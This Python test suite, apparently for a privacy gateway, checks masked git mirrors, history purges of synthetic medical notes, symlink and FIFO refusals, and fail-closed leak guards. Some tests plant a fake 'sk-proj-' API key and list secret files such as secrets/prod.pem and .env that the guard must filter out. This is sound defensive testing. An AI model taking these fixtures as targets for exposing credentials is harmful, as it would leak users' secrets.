                source_root=src_empty,
                mirror_root=mir_empty,
                state_dir=state_empty,
                profile="vault",
            )
            res_empty = sync_project_mirror(cfg_empty)
            self.assertTrue(res_empty.committed)
            self.assertTrue(self._is_sha40(res_empty.commit_sha))
            self.assertEqual(res_empty.commit_sha, masked_mirror._git_head_sha(mir_empty))
            reset_empty = subprocess.run(
                ["git", "reset", "--mixed", "HEAD"],
                cwd=str(mir_empty),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(reset_empty.returncode, 0, reset_empty.stderr)

            # Subsequent incremental sync on empty mirror is a clean no-op.
            res_empty_noop = sync_project_mirror(cfg_empty, force_full=False)
            self.assertFalse(res_empty_noop.committed)
            self.assertEqual(res_empty_noop.commit_sha, res_empty.commit_sha)

            # 2. All-STRICT source directory (initial sync + policy-tightening purge rebuild).
            src_strict = root / "src_strict"
            mir_strict = root / "mir_strict"
            state_strict = root / "state_strict"
            (src_strict / "health").mkdir(parents=True)
            (src_strict / "health" / "lab.md").write_text("HbA1c 6.9% insulin 8 units\n", encoding="utf-8")

            cfg_all_strict = ProjectMirrorConfig(
                project_id="all-strict",
                source_root=src_strict,
                mirror_root=mir_strict,
                state_dir=state_strict,
                profile="vault",
                exclude_strict=True,
                strict_stub_text="",
            )
            res_strict_init = sync_project_mirror(cfg_all_strict)
            self.assertTrue(res_strict_init.committed)
            self.assertEqual(res_strict_init.strict_excluded_count, 1)
            self.assertTrue(self._is_sha40(res_strict_init.commit_sha))
            self.assertEqual(res_strict_init.commit_sha, masked_mirror._git_head_sha(mir_strict))
            reset_strict_init = subprocess.run(
                ["git", "reset", "--mixed", "HEAD"],
                cwd=str(mir_strict),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(reset_strict_init.returncode, 0, reset_strict_init.stderr)

            # Also verify tightening from loose -> all-strict with purge_git_history=True
            # produces a valid empty HEAD commit with zero leaked history.
            mir_tighten = root / "mir_tighten"
            state_tighten = root / "state_tighten"
            cfg_loose = ProjectMirrorConfig(
                project_id="all-strict-tighten",
                source_root=src_strict,
                mirror_root=mir_tighten,
                state_dir=state_tighten,
                profile="vault",
                exclude_strict=False,
            )
            res_loose = sync_project_mirror(cfg_loose)
            self.assertTrue(self._is_sha40(res_loose.commit_sha))

            cfg_tight = ProjectMirrorConfig(
                project_id="all-strict-tighten",
                source_root=src_strict,
                mirror_root=mir_tighten,
                state_dir=state_tighten,
                profile="vault",
                exclude_strict=True,
                strict_stub_text="",
            )
            res_tight = sync_project_mirror(cfg_tight)
            self.assertTrue(res_tight.committed)
            self.assertTrue(self._is_sha40(res_tight.commit_sha))
            self.assertNotEqual(res_tight.commit_sha, res_loose.commit_sha)
            self.assertEqual(res_tight.commit_sha, masked_mirror._git_head_sha(mir_tighten))
            git_log_tight = subprocess.run(
                ["git", "log", "--all", "-p"],
                cwd=str(mir_tighten),
                capture_output=True,
                text=True,
                check=True,
            ).stdout
            self.assertNotIn("HbA1c", git_log_tight)
            self.assertNotIn("insulin", git_log_tight)
            reset_tight = subprocess.run(
                ["git", "reset", "--mixed", "HEAD"],
                cwd=str(mir_tighten),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(reset_tight.returncode, 0, reset_tight.stderr)

    def test_preexisting_unborn_head_without_prior_state_purges_unpurged_refs_and_head_lock(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-unborn-no-state-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            state = root / "state"
            (src / "notes").mkdir(parents=True)
            (src / "health").mkdir(parents=True)

            (src / "notes" / "alpha.md").write_text("Owner: Clara Vance\nStatus: Active\n", encoding="utf-8")
            (src / "health" / "lab.md").write_text("HbA1c 6.9% insulin 8 units\n", encoding="utf-8")

            # Initial brand-new mirror should skip the extra `_reset_mirror_git_history` call.
            cfg_loose = ProjectMirrorConfig(
                project_id="unborn-no-state",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="vault",
                exclude_strict=False,
            )
            with mock.patch.object(
                masked_mirror,
                "_reset_mirror_git_history",
                wraps=masked_mirror._reset_mirror_git_history,
            ) as reset_spy:
                res_initial = sync_project_mirror(cfg_loose)
                reset_spy.assert_not_called()

            old_head = res_initial.commit_sha
            self.assertTrue(self._is_sha40(old_head))
            self.assertEqual(old_head, masked_mirror._git_head_sha(mir))

            # Clear `state_dir` so `has_prior_state` is False on the next sync.
            shutil.rmtree(state)

            # Switch HEAD to an unborn branch while leaving the unpurged `refs/heads/mirror-base`
            # commit intact, and drop a stale `.git/HEAD.lock`.
            subprocess.run(
                ["git", "symbolic-ref", "HEAD", "refs/heads/other"],
                cwd=str(mir),
                check=True,
                capture_output=True,
            )
            (mir / ".git" / "HEAD.lock").write_text("", encoding="utf-8")
            self.assertIsNone(masked_mirror._git_head_sha(mir))
            self.assertTrue(masked_mirror._git_ref_exists(mir, "refs/heads/mirror-base"))

            # Re-sync with strict exclusions and no prior state: must scrub `.git` completely,
            # purge the unpurged `refs/heads/mirror-base` commit, clear `.git/HEAD.lock`, and
            # produce a fresh 1-commit `mirror-base` with zero old history.
            cfg_strict = ProjectMirrorConfig(
                project_id="unborn-no-state",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="vault",
                exclude_strict=True,
                strict_stub_text="",
            )
            res_recovered = sync_project_mirror(cfg_strict, force_full=False)
            self.assertTrue(res_recovered.committed)
            self.assertTrue(self._is_sha40(res_recovered.commit_sha))
            self.assertNotEqual(res_recovered.commit_sha, old_head)
            self.assertEqual(res_recovered.commit_sha, masked_mirror._git_head_sha(mir))
            self.assertFalse((mir / ".git" / "HEAD.lock").exists())
            self.assertFalse((mir / "health" / "lab.md").exists())

            branch_after = subprocess.run(
                ["git", "rev-parse", "--abbrev-ref", "HEAD"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=True,
            ).stdout.strip()
            self.assertEqual(branch_after, "mirror-base")

            rev_count = subprocess.run(
                ["git", "rev-list", "--all", "--count"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=True,
            ).stdout.strip()
            self.assertEqual(rev_count, "1")

            old_obj_check = subprocess.run(
                ["git", "cat-file", "-e", f"{old_head}^{{commit}}"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertNotEqual(old_obj_check.returncode, 0)

            git_log_all = subprocess.run(
                ["git", "log", "--all", "-p"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=True,
            ).stdout
            self.assertNotIn("HbA1c", git_log_all)
            self.assertNotIn("insulin", git_log_all)

            status_after = subprocess.run(
                ["git", "status", "--porcelain"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=True,
            ).stdout.strip()
            self.assertEqual(status_after, "")

            reset_after = subprocess.run(
                ["git", "reset", "--mixed", "HEAD"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(reset_after.returncode, 0, reset_after.stderr)

            # Force-full sync skips `_git_dirty_mirror_paths` (S1).
            with mock.patch.object(
                masked_mirror,
                "_git_dirty_mirror_paths",
                wraps=masked_mirror._git_dirty_mirror_paths,
            ) as dirty_spy:
                sync_project_mirror(cfg_strict, force_full=True)
                dirty_spy.assert_not_called()

            # Symlink `.git` fails closed with MirrorSecurityError before repo initialization.
            mir_sym = root / "mir_sym"
            state_sym = root / "state_sym"
            decoy_git = root / "decoy_git"
            mir_sym.mkdir()
            decoy_git.mkdir()
            os.symlink(decoy_git, mir_sym / ".git")
            cfg_sym = ProjectMirrorConfig(
                project_id="unborn-symlink-git",
                source_root=src,
                mirror_root=mir_sym,
                state_dir=state_sym,
                profile="vault",
            )
            with self.assertRaisesRegex(MirrorSecurityError, r"Refusing symlink \.git"):
                sync_project_mirror(cfg_sym)


class CompactMirrorMapTests(unittest.TestCase):
    """Test `build_compact_mirror_map` Turn-1 masked layout helper and leak guards."""

    def test_exported_in_core_and_excludes_strict_and_real_names(self) -> None:
        self.assertIs(core_build_compact_mirror_map, build_compact_mirror_map)
        self.assertEqual(build_compact_mirror_map([]), "")

        with tempfile.TemporaryDirectory(prefix="mirror_map_") as tmp:
            root = Path(tmp)
            vault_src = root / "vault_src"
            vault_mir = root / "vault_mir"
            vault_state = root / "vault_state"
            (vault_src / "people").mkdir(parents=True)
            (vault_src / "notes").mkdir(parents=True)
            (vault_src / "health").mkdir(parents=True)
            (vault_src / "README.md").write_text("# Workspace Index\n", encoding="utf-8")
            (vault_src / "people" / "Clara Mercer.md").write_text(
                "Met Clara Mercer at Northbridge Holdings.\n", encoding="utf-8"
            )
            (vault_src / "notes" / "roadmap.md").write_text("Q4 milestones.\n", encoding="utf-8")
            (vault_src / "health" / "blood_panel.md").write_text(
                "Ferritin 45, HbA1c 5.2, medical diagnosis report.\n", encoding="utf-8"
            )

            code_src = root / "code_src"
            code_mir = root / "code_mir"
            code_state = root / "code_state"
            (code_src / "src").mkdir(parents=True)
            (code_src / "tests").mkdir(parents=True)
            (code_src / "pyproject.toml").write_text("[project]\nname = 'demo'\n", encoding="utf-8")
            (code_src / "src" / "main.py").write_text("def run():\n    return 1\n", encoding="utf-8")
            (code_src / "tests" / "test_main.py").write_text("def test_ok():\n    assert True\n", encoding="utf-8")

            unsynced_cfg = ProjectMirrorConfig(
                project_id="pending-proj",
                source_root=root / "pending_src",
                mirror_root=root / "pending_mir",
                state_dir=root / "pending_state",
                profile="code",
            )
            vault_cfg = ProjectMirrorConfig(
                project_id="vault-demo",
                source_root=vault_src,
                mirror_root=vault_mir,
                state_dir=vault_state,
                profile="vault",
                exclude_strict=True,
                seed_entities=False,
            )
            code_cfg = ProjectMirrorConfig(
                project_id="code-demo",
                source_root=code_src,
                mirror_root=code_mir,
                state_dir=code_state,
                profile="code",
                seed_entities=False,
            )

            sync_project_mirror(vault_cfg)
            sync_project_mirror(code_cfg)

            # Also mark one synthetic manifest entry as blocked to verify blocked exclusion.
            v_store = ProjectPseudonymStore.load(vault_state, project_id="vault-demo")
            v_store.file_manifest["secret_blocked/leak_doc.md"] = {
                "mirror_relpath": "secret_blocked/leak_doc.md",
                "excluded_strict": False,
                "blocked": True,
            }
            v_store.save()

            out1 = build_compact_mirror_map([vault_cfg, code_cfg, unsynced_cfg])
            out2 = build_compact_mirror_map([vault_cfg, code_cfg, unsynced_cfg])
            self.assertEqual(out1, out2, "Mirror map must be strictly deterministic")

            self.assertIn("Workspace 'vault-demo' (vault, 3 files):", out1)
            self.assertIn("Workspace 'code-demo' (code, 3 files):", out1)
            self.assertIn("Workspace 'pending-proj' (code, 0 files — not synced)", out1)
            self.assertIn("README.md", out1)
            self.assertIn("people/ (1 file): PERSON_", out1)
            self.assertIn("notes/ (1 file): roadmap.md", out1)
            self.assertIn("src/ (1 file): main.py", out1)
            self.assertIn("tests/ (1 file): test_main.py", out1)

            # ZERO real unmasked person names, STRICT paths, or blocked entries may appear!
            self.assertNotIn("Clara Mercer", out1)
            self.assertNotIn("health/", out1)
            self.assertNotIn("blood_panel", out1)
            self.assertNotIn("secret_blocked", out1)
            self.assertNotIn("leak_doc", out1)
            self.assertNotIn(str(vault_src), out1)

    def test_respects_max_chars_and_max_entries_per_project_utf8_safe(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mirror_map_caps_") as tmp:
            root = Path(tmp)
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            for i in range(12):
                d = src / f"dir_{i:02d}"
                d.mkdir(parents=True)
                for j in range(5):
                    (d / f"café_{j}.txt").write_text(f"doc {i}-{j}\n", encoding="utf-8")
            for k in range(6):
                (src / f"root_{k}.md").write_text("root\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="large-proj",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="code",
                seed_entities=False,
            )
            sync_project_mirror(cfg)

            capped_entries = build_compact_mirror_map([cfg], max_chars=2000, max_entries_per_project=6)
            self.assertIn("more folders)", capped_entries)
            self.assertLessEqual(len(capped_entries), 2000)

            for tiny_cap in (120, 40, 12, 3):
                bounded = build_compact_mirror_map([cfg], max_chars=tiny_cap, max_entries_per_project=50)
                self.assertLessEqual(len(bounded), tiny_cap)
                bounded.encode("utf-8")

            with self.assertRaises(ContractValidationError):
                build_compact_mirror_map([cfg], max_chars=0)
            with self.assertRaises(ContractValidationError):
                build_compact_mirror_map([cfg], max_entries_per_project=0)
            with self.assertRaises(ContractValidationError):
                build_compact_mirror_map("not-a-sequence")  # type: ignore[arg-type]

    def test_fail_closed_leak_guard_blocks_unmasked_manifest_and_supports_encrypted_store(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mirror_map_sec_") as tmp:
            root = Path(tmp)
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            src.mkdir()
            (src / "notes.md").write_text("hello\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="sec-proj",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
                seed_entities=False,
            )
            sync_project_mirror(cfg)

            # Tamper manifest with an unmasked API key in mirror_relpath -> MUST fail closed!
            store = ProjectPseudonymStore.load(st, project_id="sec-proj")
            synthetic_secret = "sk-" + "proj-" + "1234567890abcdefghij1234567890ab"
            store.file_manifest["notes.md"]["mirror_relpath"] = f"leaked/{synthetic_secret}.md"
            store.save()
            with self.assertRaises(MirrorSecurityError):
                build_compact_mirror_map([cfg])

            # Tamper manifest with an unmasked real stem -> MUST fail closed!
            store.file_manifest["notes.md"]["mirror_relpath"] = "people/Clara Mercer.md"
            store.real_stem_to_mirror_stem["Clara Mercer"] = "<<PERSON_abc_1>>"
            store.save()
            with self.assertRaises(MirrorSecurityError):
                build_compact_mirror_map([cfg])

            # Clean manifest again -> succeeds.
            store.file_manifest["notes.md"]["mirror_relpath"] = "people/<<PERSON_abc_1>>.md"
            store.save()
            clean_map = build_compact_mirror_map([cfg])
            self.assertIn("people/ (1 file): <<PERSON_abc_1>>.md", clean_map)
            self.assertNotIn("Clara Mercer", clean_map)

            # Encrypted store requires keystore and succeeds when provided.
            enc_src = root / "enc_src"
            enc_mir = root / "enc_mir"
            enc_st = root / "enc_state"
            enc_src.mkdir()
            (enc_src / "readme.md").write_text("encrypted test\n", encoding="utf-8")
            enc_cfg = ProjectMirrorConfig(
                project_id="enc-proj",
                source_root=enc_src,
                mirror_root=enc_mir,
                state_dir=enc_st,
                profile="code",
                seed_entities=False,
            )
            ks = InMemoryKeyStore()
            enc_store = ProjectPseudonymStore(
                enc_st,
                "enc-proj",
                encrypt_at_rest=True,
                keystore=ks,
                aead_cls=_StubMirrorAEAD,
            )
            enc_store.file_manifest["readme.md"] = {
                "mirror_relpath": "readme.md",
                "excluded_strict": False,
            }
            enc_store.save()

            with self.assertRaises(MirrorSecurityError):
                build_compact_mirror_map([enc_cfg], keystore=None)

            orig_load = ProjectPseudonymStore.load
            with mock.patch.object(
                ProjectPseudonymStore,
                "load",
                side_effect=lambda sdir, project_id=None, keystore=None: orig_load(
                    sdir, project_id=project_id, keystore=keystore, aead_cls=_StubMirrorAEAD
                ),
            ):
                enc_map = build_compact_mirror_map([enc_cfg], keystore=ks)
            self.assertIn("Workspace 'enc-proj' (code, 1 file):", enc_map)
            self.assertIn("readme.md", enc_map)

    def test_compact_mirror_map_closes_all_four_outbound_leak_bypasses(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mirror_map_bypasses_") as tmp:
            root = Path(tmp)

            # Bypass 1: non-root excluded STRICT path (`health/blood_panel.md`) smuggled via another entry
            # or same non-trivial basename in another folder MUST fail closed.
            v_src = root / "v_src"
            v_mir = root / "v_mir"
            v_st = root / "v_state"
            (v_src / "health").mkdir(parents=True)
            (v_src / "notes").mkdir(parents=True)
            (v_src / "README.md").write_text("# Root\n", encoding="utf-8")
            (v_src / "health" / "README.md").write_text("Medical notes index.\n", encoding="utf-8")
            (v_src / "health" / "blood_panel.md").write_text("Ferritin 45 medical report.\n", encoding="utf-8")
            (v_src / "notes" / "roadmap.md").write_text("Q4 plan.\n", encoding="utf-8")

            v_cfg = ProjectMirrorConfig(
                project_id="bypass1-vault",
                source_root=v_src,
                mirror_root=v_mir,
                state_dir=v_st,
                profile="vault",
                exclude_strict=True,
                seed_entities=False,
            )
            sync_project_mirror(v_cfg)

            # Generic excluded stem (`health/README.md`) must NOT false-positive on root `README.md`.
            clean_v = build_compact_mirror_map([v_cfg])
            self.assertIn("README.md", clean_v)
            self.assertNotIn("blood_panel", clean_v)

            # Tamper: another entry re-exposes `health/blood_panel.md` -> MUST fail closed.
            v_store = ProjectPseudonymStore.load(v_st, project_id="bypass1-vault")
            v_store.file_manifest["notes/roadmap.md"]["mirror_relpath"] = "health/blood_panel.md"
            v_store.save()
            with self.assertRaises(MirrorSecurityError):
                build_compact_mirror_map([v_cfg])

            # Tamper: another entry exposes the non-trivial basename in a different directory -> MUST fail closed.
            v_store.file_manifest["notes/roadmap.md"]["mirror_relpath"] = "archive/blood_panel.md"
            v_store.save()
            with self.assertRaises(MirrorSecurityError):
                build_compact_mirror_map([v_cfg])

            # Restore clean manifest.
            v_store.file_manifest["notes/roadmap.md"]["mirror_relpath"] = "notes/roadmap.md"
            v_store.save()

            # Bypass 2: empty `file_manifest` fallback to `mirror_relpath_to_real_relpath`
            # MUST still filter out hard-locked secret files and STRICT vault files,
            # including backslash-delimited relpaths on POSIX.
            v_store.file_manifest.clear()
            fallback_pairs = {
                "notes/roadmap.md": "notes/roadmap.md",
                "health/blood_panel.md": "health/blood_panel.md",
                "docs/win_blood_panel.md": "health\\blood_panel.md",
                "secrets/prod.pem": "secrets/prod.pem",
                "docs/win_prod.pem": "secrets\\prod.pem",
                ".env": ".env",
            }
            v_store.mirror_relpath_to_real_relpath = dict(fallback_pairs)
            v_store.real_relpath_to_mirror_relpath = {v: k for k, v in fallback_pairs.items()}
            v_store.save()
            fallback_map = build_compact_mirror_map([v_cfg])
            self.assertIn("Workspace 'bypass1-vault' (vault, 1 file):", fallback_map)
            self.assertIn("roadmap.md", fallback_map)
            self.assertNotIn("blood_panel", fallback_map)
            self.assertNotIn("win_blood_panel", fallback_map)
            self.assertNotIn("prod.pem", fallback_map)
            self.assertNotIn("win_prod.pem", fallback_map)
            self.assertNotIn(".env", fallback_map)

            # Bypass 3: unmasked `store.mask_to_real` org/entity name (e.g. `Northbridge Holdings`)
            # and case-insensitive `real_stem_to_mirror_stem` leak MUST fail closed.
            v_store.file_manifest = {
                "notes/roadmap.md": {
                    "mirror_relpath": "Northbridge Holdings/memo.md",
                    "excluded_strict": False,
                }
            }
            sess_org = v_store.build_airlock_session(v_cfg)
            sess_org.mask(
                "Met at Northbridge Holdings.",
                known_entities=[("Northbridge Holdings", "ORG")],
            )
            v_store.sync_from_vault(sess_org.vault)
            v_store.save()
            with self.assertRaises(MirrorSecurityError):
                build_compact_mirror_map([v_cfg])

            # Case-insensitive real stem check (`clara mercer` vs `Clara Mercer`).
            v_store.file_manifest["notes/roadmap.md"]["mirror_relpath"] = "people/clara mercer.md"
            v_store.real_stem_to_mirror_stem["Clara Mercer"] = "<<PERSON_abc123_1>>"
            v_store.mirror_stem_to_real_stem["<<PERSON_abc123_1>>"] = "Clara Mercer"
            v_store.save()
            with self.assertRaises(MirrorSecurityError):
                build_compact_mirror_map([v_cfg])

            # Bypass 4: `cfg.custom_strip_terms` (`ProjectTopSecret_notes.py`) on a `code` profile mirror
            # MUST fail closed.
            c_src = root / "c_src"
            c_mir = root / "c_mir"
            c_st = root / "c_state"
            (c_src / "src").mkdir(parents=True)
            (c_src / "src" / "ProjectTopSecret_notes.py").write_text("x = 1\n", encoding="utf-8")
            c_cfg = ProjectMirrorConfig(
                project_id="bypass4-code",
                source_root=c_src,
                mirror_root=c_mir,
                state_dir=c_st,
                profile="code",
                custom_strip_terms=("ProjectTopSecret",),
                seed_entities=False,
            )
            sync_project_mirror(c_cfg)
            c_store = ProjectPseudonymStore.load(c_st, project_id="bypass4-code")
            c_store.file_manifest["src/ProjectTopSecret_notes.py"] = {
                "mirror_relpath": "src/ProjectTopSecret_notes.py",
                "excluded_strict": False,
            }
            c_store.save()
            with self.assertRaises(MirrorSecurityError):
                build_compact_mirror_map([c_cfg])


class ParallelNewmeanAndSyncProgressTests(unittest.TestCase):
    """Tests for 5x parallel `newmean_pii` pre-detection and `0600` `sync_progress.json`."""

    def test_airlock_mask_precomputed_ner_spans_reuses_spans_and_fails_closed_on_mismatch(self) -> None:
        from gateway.core.airlock import (
            AirlockConfig,
            AirlockSession,
            CompositeEntityDetector,
            EntitySpan,
            HeuristicEntityDetector,
            NewmeanPiiSpanDetector,
        )

        detect_calls = 0

        class _FakeRedactor:
            def detect(self, text: str) -> list[dict[str, Any]]:
                nonlocal detect_calls
                detect_calls += 1
                needle = "Karel Vermeer"
                idx = text.find(needle)
                if idx == -1:
                    return []
                return [{"start": idx, "end": idx + len(needle), "label": "PERSON", "score": 0.99}]

        nm = NewmeanPiiSpanDetector(redactor=_FakeRedactor())
        det = CompositeEntityDetector([HeuristicEntityDetector(), nm])
        text = "Met with Karel Vermeer about the roadmap."

        # Precompute once on detector
        pre_spans = nm.detect(text)
        self.assertEqual(detect_calls, 1)
        self.assertEqual(len(pre_spans), 1)

        sess = AirlockSession("sess-precomp", config=AirlockConfig(newmean_pii_enabled=True), detector=det)
        res = sess.mask(text, precomputed_ner_spans=pre_spans)
        # Must NOT invoke newmean redactor a second time!
        self.assertEqual(detect_calls, 1)
        self.assertNotIn("Karel Vermeer", res.masked_text)
        self.assertIn("<<PERSON_", res.masked_text)

        # Mismatched span text MUST fail closed with ValueError.
        bad_span = EntitySpan(start=0, end=3, label="PERSON", text="XXX", source="newmean_pii")
        with self.assertRaises(ValueError):
            sess.mask(text, precomputed_ner_spans=[bad_span])

        # Non-sequence, str/bytes/bytearray (empty or non-empty), and bool bounds MUST fail closed!
        for bad_container in ("", "abc", b"", b"abc", bytearray(), {}, set(), 123):
            with self.assertRaises(ValueError, msg=f"Should reject {bad_container!r}"):
                sess.mask(text, precomputed_ner_spans=bad_container)  # type: ignore[arg-type]

        bool_span = EntitySpan(start=False, end=True, label="PERSON", text=text[0:1], source="newmean_pii")  # type: ignore[arg-type]
        with self.assertRaises(ValueError):
            sess.mask(text, precomputed_ner_spans=[bool_span])

        # Custom detector branch MUST honor `newmean_pii_enabled=False` and NOT merge precomputed spans.
        class _EmptyCustomDetector:
            def detect(self, raw: str, **kwargs: Any) -> list[EntitySpan]:
                return []

        custom_sess = AirlockSession(
            "sess-custom-disabled",
            config=AirlockConfig(newmean_pii_enabled=False),
            detector=_EmptyCustomDetector(),  # type: ignore[arg-type]
        )
        res_disabled = custom_sess.mask(text, precomputed_ner_spans=pre_spans)
        self.assertEqual(res_disabled.masked_text, text)

    def test_noop_incremental_sync_does_not_warm_newmean_redactor_or_spawn_pool(self) -> None:
        import types
        from unittest import mock
        from gateway.core import airlock as airlock_mod
        from gateway.core import masked_mirror as mm_mod

        create_calls = 0

        class _CountingRedactor:
            def detect(self, text: str) -> list[dict[str, Any]]:
                return []

        def _fake_create_redactor(**kwargs: Any) -> _CountingRedactor:
            nonlocal create_calls
            create_calls += 1
            return _CountingRedactor()

        fake_mod = types.ModuleType("newmean_pii")
        fake_mod.create_redactor = _fake_create_redactor  # type: ignore[attr-defined]

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            src = root / "noop_vault"
            src.mkdir()
            for i in range(4):
                (src / f"note_{i}.md").write_text(f"Hello world {i}.\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="noop-lazy",
                source_root=src,
                mirror_root=root / "mir",
                state_dir=root / "state",
                profile="vault",
                seed_entities=False,
            )

            with mock.patch.dict(sys.modules, {"newmean_pii": fake_mod}):
                res1 = sync_project_mirror(cfg, max_parallel_workers=4)
                self.assertEqual(res1.synced_files, 4)
                self.assertEqual(create_calls, 1)

                # Second incremental sync with zero file changes MUST NOT warm redactor or create ThreadPoolExecutor!
                with (
                    mock.patch.object(
                        airlock_mod.NewmeanPiiSpanDetector,
                        "_ensure_redactor",
                        side_effect=AssertionError("_ensure_redactor must not be called on no-op sync"),
                    ),
                    mock.patch.object(
                        mm_mod,
                        "ThreadPoolExecutor",
                        side_effect=AssertionError("ThreadPoolExecutor must not be spawned on no-op sync"),
                    ),
                ):
                    res2 = sync_project_mirror(cfg, max_parallel_workers=4)
                self.assertEqual(res2.synced_files, 0)
                self.assertEqual(res2.unchanged_files, 4)

    def test_sync_lock_refuses_fifo_without_blocking(self) -> None:
        from gateway.core.masked_mirror import MIRROR_SYNC_LOCK_FILENAME, _acquire_mirror_sync_lock

        if not hasattr(os, "mkfifo"):
            self.skipTest("mkfifo not supported on this platform")
        with tempfile.TemporaryDirectory() as tmp:
            sdir = Path(tmp) / "state"
            sdir.mkdir()
            fifo_path = sdir / MIRROR_SYNC_LOCK_FILENAME
            os.mkfifo(fifo_path, 0o600)
            with self.assertRaises(MirrorSecurityError):
                _acquire_mirror_sync_lock(sdir)

    def test_parallel_newmean_pre_detection_matches_sequential_identically_and_runs_concurrently(self) -> None:
        import threading
        import types
        from unittest import mock
        from gateway.core.airlock import TYPED_TOKEN_RE

        active_lock = threading.Lock()
        active_now = 0
        max_concurrent = 0
        detect_calls = 0

        class _ConcurrentFakeRedactor:
            def detect(self, text: str) -> list[dict[str, Any]]:
                nonlocal active_now, max_concurrent, detect_calls
                with active_lock:
                    active_now += 1
                    detect_calls += 1
                    if active_now > max_concurrent:
                        max_concurrent = active_now
                try:
                    # Sleep releases GIL just like native newmean_pii inference.
                    time.sleep(0.015)
                    spans: list[dict[str, Any]] = []
                    for needle, label in (
                        ("Karel Vermeer", "PERSON"),
                        ("Nora Lindqvist", "PERSON"),
                        ("Northbridge Holdings", "ORG"),
                    ):
                        pos = 0
                        while True:
                            idx = text.find(needle, pos)
                            if idx == -1:
                                break
                            spans.append(
                                {
                                    "start": idx,
                                    "end": idx + len(needle),
                                    "label": label,
                                    "score": 0.98,
                                }
                            )
                            pos = idx + len(needle)
                    return spans
                finally:
                    with active_lock:
                        active_now -= 1

        fake_mod = types.ModuleType("newmean_pii")
        fake_mod.create_redactor = lambda **kwargs: _ConcurrentFakeRedactor()  # type: ignore[attr-defined]

        def _normalize_tokens(text: str) -> str:
            seen: dict[str, str] = {}

            def _sub(m: re.Match[str]) -> str:
                tok = m.group(0)
                if tok not in seen:
                    lbl = tok[2:].split("_", 1)[0]
                    seen[tok] = f"<<{lbl}_NORM_{len(seen) + 1}>>"
                return seen[tok]

            return TYPED_TOKEN_RE.sub(_sub, text)

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            src = root / "vault_src"
            (src / "notes").mkdir(parents=True)
            (src / "health").mkdir(parents=True)
            # 46 normal files (crosses 40-file batch boundary!) + 2 STRICT files
            for i in range(46):
                (src / "notes" / f"note_{i:02d}.md").write_text(
                    f"# Weekly Sync {i}\n"
                    f"Met with Karel Vermeer and Nora Lindqvist from Northbridge Holdings.\n"
                    f"Related link: [[note_{(i + 1) % 46:02d}|Karel Vermeer summary]]\n"
                    f"Contact: karel.vermeer@northbridge.example\n"
                    f"Local ref: ~/private/scratch_{i}.txt\n",
                    encoding="utf-8",
                )
            (src / "health" / "blood_panel.md").write_text(
                "Ferritin 45 ng/mL, HbA1c 5.2% for Karel Vermeer.\n",
                encoding="utf-8",
            )
            (src / "secrets.env").write_text("API_KEY=sk-proj-abc1234567890abcdef123456\n", encoding="utf-8")

            with mock.patch.dict(sys.modules, {"newmean_pii": fake_mod}):
                # Sequential baseline (max_parallel_workers=1)
                cfg_seq = ProjectMirrorConfig(
                    project_id="equiv-seq",
                    source_root=src,
                    mirror_root=root / "mir_seq",
                    state_dir=root / "st_seq",
                    profile="vault",
                    seed_entities=False,
                )
                detect_calls = 0
                max_concurrent = 0
                t0 = time.monotonic()
                res_seq = sync_project_mirror(cfg_seq, max_parallel_workers=1)
                seq_elapsed = time.monotonic() - t0
                seq_calls = detect_calls

                # Parallel run (max_parallel_workers=6)
                cfg_par = ProjectMirrorConfig(
                    project_id="equiv-par",
                    source_root=src,
                    mirror_root=root / "mir_par",
                    state_dir=root / "st_par",
                    profile="vault",
                    seed_entities=False,
                )
                detect_calls = 0
                max_concurrent = 0
                t1 = time.monotonic()
                res_par = sync_project_mirror(cfg_par, max_parallel_workers=6)
                par_elapsed = time.monotonic() - t1
                par_calls = detect_calls

            # Must actually run across >= 2 concurrent threads and speed up significantly.
            self.assertGreaterEqual(max_concurrent, 2)
            self.assertLess(par_elapsed, seq_elapsed)
            # Zero duplicate detect() calls vs sequential (even fewer thanks to unique path-segment dedup!).
            self.assertLessEqual(par_calls, seq_calls)

            # Counts, STRICT exclusions, blocked files, and masked outputs must be 100% identical.
            self.assertEqual(res_par.scanned_files, res_seq.scanned_files)
            self.assertEqual(res_par.synced_files, res_seq.synced_files)
            self.assertEqual(res_par.strict_excluded_count, res_seq.strict_excluded_count)
            self.assertGreaterEqual(res_par.strict_excluded_count, 2)
            self.assertEqual(res_par.blocked_files, res_seq.blocked_files)
            self.assertEqual(res_par.entities_masked_counts, res_seq.entities_masked_counts)
            self.assertEqual(res_par.permanent_strip_counts, res_seq.permanent_strip_counts)

            st_seq = ProjectPseudonymStore.load(cfg_seq.state_dir, "equiv-seq")
            st_par = ProjectPseudonymStore.load(cfg_par.state_dir, "equiv-par")
            self.assertEqual(set(st_par.real_to_mask.keys()), set(st_seq.real_to_mask.keys()))
            self.assertEqual(st_par.strict_excluded_files(), st_seq.strict_excluded_files())

            for rel, meta_seq in sorted(st_seq.file_manifest.items()):
                meta_par = st_par.file_manifest[rel]
                self.assertEqual(meta_par["excluded_strict"], meta_seq["excluded_strict"])
